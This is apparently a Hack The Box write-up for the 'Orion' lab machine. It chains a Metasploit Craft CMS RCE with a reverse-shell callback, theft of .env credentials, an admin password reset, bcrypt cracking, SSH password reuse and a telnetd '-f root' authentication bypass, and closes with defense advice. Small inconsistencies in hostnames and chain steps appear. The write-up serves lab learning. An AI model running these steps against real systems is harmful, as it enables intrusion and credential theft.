# Orion

<img width="100" height="443" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Orion/Images/ologo.png" />

## Orion - Easy

## Table of Contents
1. [User Flag](#user-flag)
2. [Root Flag](#root-flag)
3. [Key Vulnerabilities](#key-vulnerabilities)
4. [Tools & Techniques](#tools--techniques)

## User Flag

### TCP Port Scan:

First, we run an Nmap scan on our target IP to identify which TCP ports are open.

`sudo nmap -sC -sV -p- 10.129.XXX.XXX -oN nmap_full.txt`

**The results from the scan:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
|_  256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Orion Telecom
|_http-server-header: nginx/1.18.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
**Open ports:**
22/tcp - SSH
80/tcp - HTTP
We then add the target IP to /etc/hosts so that we may access it by hostname:

```
echo "10.129.xxx.xxx nimbus.htb" | sudo tee -a /etc/hosts
```

***

### 2. Web Application Enumeration

#### Initial Website Discovery

Browsing to `http://orion.htb` reveals the Orion Telecom website:

<img width="400" alt="Orion Website" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Orion/Images/o1.png" />

#### Directory Fuzzing

```bash
sudo ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://orion.htb/FUZZ -ac
```

**Results:**

| Path | Status | Size | Notes |
|------|--------|------|-------|
| `/admin` | 302 | 0 | Redirect (authentication required) |
| `/assets` | 301 | 178 | Static assets directory |
| `/index.html` | 200 | 9689 | Static homepage |
| `/index.php` | 200 | 12272 | PHP application entry point |
| `/logout` | 302 | 0 | Logout endpoint |

**Key Finding:** The presence of `index.php` indicates a PHP-based CMS framework.

### 3. Framework Identification

Further enumeration reveals:
- **Framework:** Craft CMS
- **Additional Framework:** Yii2 (PHP framework)
- **Notable Finding:** Debug module is exposed (security misconfiguration)

### 4. Craft CMS Exploitation

#### Identifying the Vulnerability

Craft CMS version in use is vulnerable to **unauthenticated Remote Code Execution (RCE)** via the `assets/generate-transform` endpoint.

#### Exploitation via Metasploit

Launch Metasploit and use the corresponding Craft CMS exploit:

```bash
msfconsole
use exploit/linux/http/craftcms_preauth_rce_cve_2025_32432
set RHOSTS orion.htb
set LHOST 10.10.14.XXX  # Your tun0 IP
set PAYLOAD cmd/unix/reverse_bash
run
```

**Result:** Reverse shell as `www-data` (web server user)

<img width="600" alt="image" src="https://github.com/user-attachments/assets/e71fca6a-f02c-4190-aa9c-6554ae505801" />


### 5. Credential Extraction

#### Accessing Craft CMS Configuration

From the www-data shell, locate and read the Craft CMS environment file:

```bash
cat /var/www/html/craft/.env
```

**Retrieved Database Credentials:**

```
CRAFT_DB_USER=root
CRAFT_DB_PASSWORD=SuperSecureCraft123Pass!
CRAFT_DB_DATABASE=orion
```

<img width="600" alt="image" src="https://github.com/user-attachments/assets/0a44adb5-847d-4a0e-9c68-57977458e622" />

#### Accessing Craft CMS CLI Tools

With www-data shell access, we can use Craft CMS's built-in CLI commands to interact with the application. First, list available admin users:

```bash
php craft users/list-admins
```

**Output:**
```
1 admin user found:
    - admin (adam@orion.htb)
```

#### Resetting Admin Password

Use the Craft CMS CLI to reset the admin user's password:

```bash
php craft users/set-password admin password
```

**Output:**
```
Saving the user ... done
```

This sets the admin user's password to `password`.

#### Generating Impersonation Token

Generate an impersonation token for the admin user, which allows direct login without knowing the password:

```bash
php craft users/impersonate admin
```

**Output:**
```
Impersonation URL for "admin": http://orion.htb/admin?token=CVqIMwIywnu3SOTmF3wIl3JIdc8EMLL8
(Expires in one hour.)
```

#### Admin Panel Access

Use the impersonation URL from your browser to gain direct access to the Craft CMS admin panel as the admin user. From here, you can explore the admin interface and extract additional credentials or information.

**Result:** Access to admin panel as `admin` user

### 6. Extracting User Credentials

From the admin panel or database, extract the bcrypt password hash for the `adam` user:

```
$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS
```

#### Using John the Ripper

Crack the bcrypt hash on your Kali machine:

```bash
echo '$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS' > hash.txt
john --format=bcrypt hash.txt --wordlist=/usr/share/wordlists/rockyou.txt.gz
```

**Cracked Password:** `darkangel`

### 7. SSH Access

#### Credential Reuse Exploitation

The password `darkangel` is reused across services. Authenticate via SSH as the `adam` user:

```bash
ssh adam@orion.htb
# Password: darkangel
```

**Result:** Shell as `adam` user


---

## Root Flag

### 1. Privilege Escalation Enumeration

#### Service Discovery

After obtaining user access, enumerate running services to identify privilege escalation vectors:

```bash
ps aux | grep telnetd
netstat -tulpn | grep 23
```

**Discovery:** `telnetd` is listening on port 23 (localhost)

### 2. Telnetd Authentication Bypass

#### Identifying the Vulnerability

The telnetd service is vulnerable to authentication bypass via **environment variable injection**. By setting the `USER` environment variable to `-f root`, we can bypass authentication and directly invoke a shell as root.

#### Exploitation

From the adam shell, execute the following command:

```bash
env USER='-f root' telnet -a 127.0.0.1 23
Trying 127.0.0.1...
Connected to 127.0.0.1.
```

**Result:** Direct shell as `root` user (authentication bypassed)

### 3. Flag Capture

```bash
cat /root/root.txt
```

---

## Key Vulnerabilities

| # | Vulnerability | CVSS | Impact |
|---|---|---|---|
| 1 | Craft CMS Unauthenticated RCE | 9.8 | Initial foothold as www-data |
| 2 | Hardcoded Database Credentials | 8.8 | Database access disclosure |
| 3 | Weak Password (Bcrypt) | 7.5 | User credentials compromised |
| 4 | Credential Reuse (SSH) | 7.2 | Lateral movement to user account |
| 5 | Telnetd Authentication Bypass | 9.8 | Privilege escalation to root |
| 6 | Debug Module Exposed | 7.2 | Information disclosure |

---

## Exploitation Chain Summary

```
┌─────────────────────┐
│  Unauthenticated    │
│  Craft CMS RCE      │
│  (www-data)         │
└──────────┬──────────┘
           │
           ▼
┌─────────────────────┐
│  Extract .env       │
│  Database Creds     │
└──────────┬──────────┘
           │
           ▼
┌─────────────────────┐
│  Database Backup    │
│  Admin Hash         │
└──────────┬──────────┘
           │
           ▼
┌─────────────────────┐
│  John the Ripper    │
│  Password Crack     │
│  (darkangel)        │
└──────────┬──────────┘
           │
           ▼
┌─────────────────────┐
│  SSH Login          │
│  User adam          │
└──────────┬──────────┘
           │
           ▼
┌─────────────────────┐
│  Telnetd Auth       │
│  Bypass             │
│  (root)             │
└─────────────────────┘
```

---

## Tools & Techniques

### Reconnaissance
- `nmap` – Network port scanning
- `ffuf` – Web directory fuzzing

### Exploitation
- `msfconsole` – Metasploit Framework for RCE delivery
- `mysql`/`telnet` – Service interaction

### Post-Exploitation
- `john` – Bcrypt password cracking
- `ssh` – Secure remote access
- `netstat`/`ps` – Service enumeration

### Techniques
- Web application enumeration
- Framework identification
- Unauthenticated RCE exploitation
- Credential extraction from configuration files
- Password cracking (bcrypt)
- Credential reuse exploitation
- Environment variable injection
- Local privilege escalation

---

## Lessons Learned

### Security Issues Exploited

1. **Disabled Security Features:** Debug modules should be disabled in production
2. **Exposed Credentials:** Avoid hardcoding credentials in configuration files
3. **Weak Authentication:** Legacy services (telnetd) have authentication flaws
4. **Credential Reuse:** Different services should require different credentials
5. **Misconfiguration:** Services should follow principle of least privilege

### Defense Recommendations

- Disable or remove legacy services (telnetd, rsh, etc.)
- Implement proper secret management (environment variables, vault systems)
- Use strong, unique passwords for each service account
- Regularly patch CMS frameworks and dependencies
- Restrict debug/admin endpoints to authenticated users
- Monitor for authentication bypass attempts

---

## References

- CVE-2025-32432 - Craft CMS Pre-Authentication RCE
- CVE-2026-24061 - Telnetd Authentication Bypass
- OWASP: Hardcoded Credentials
- NIST: Credential Management Best Practices
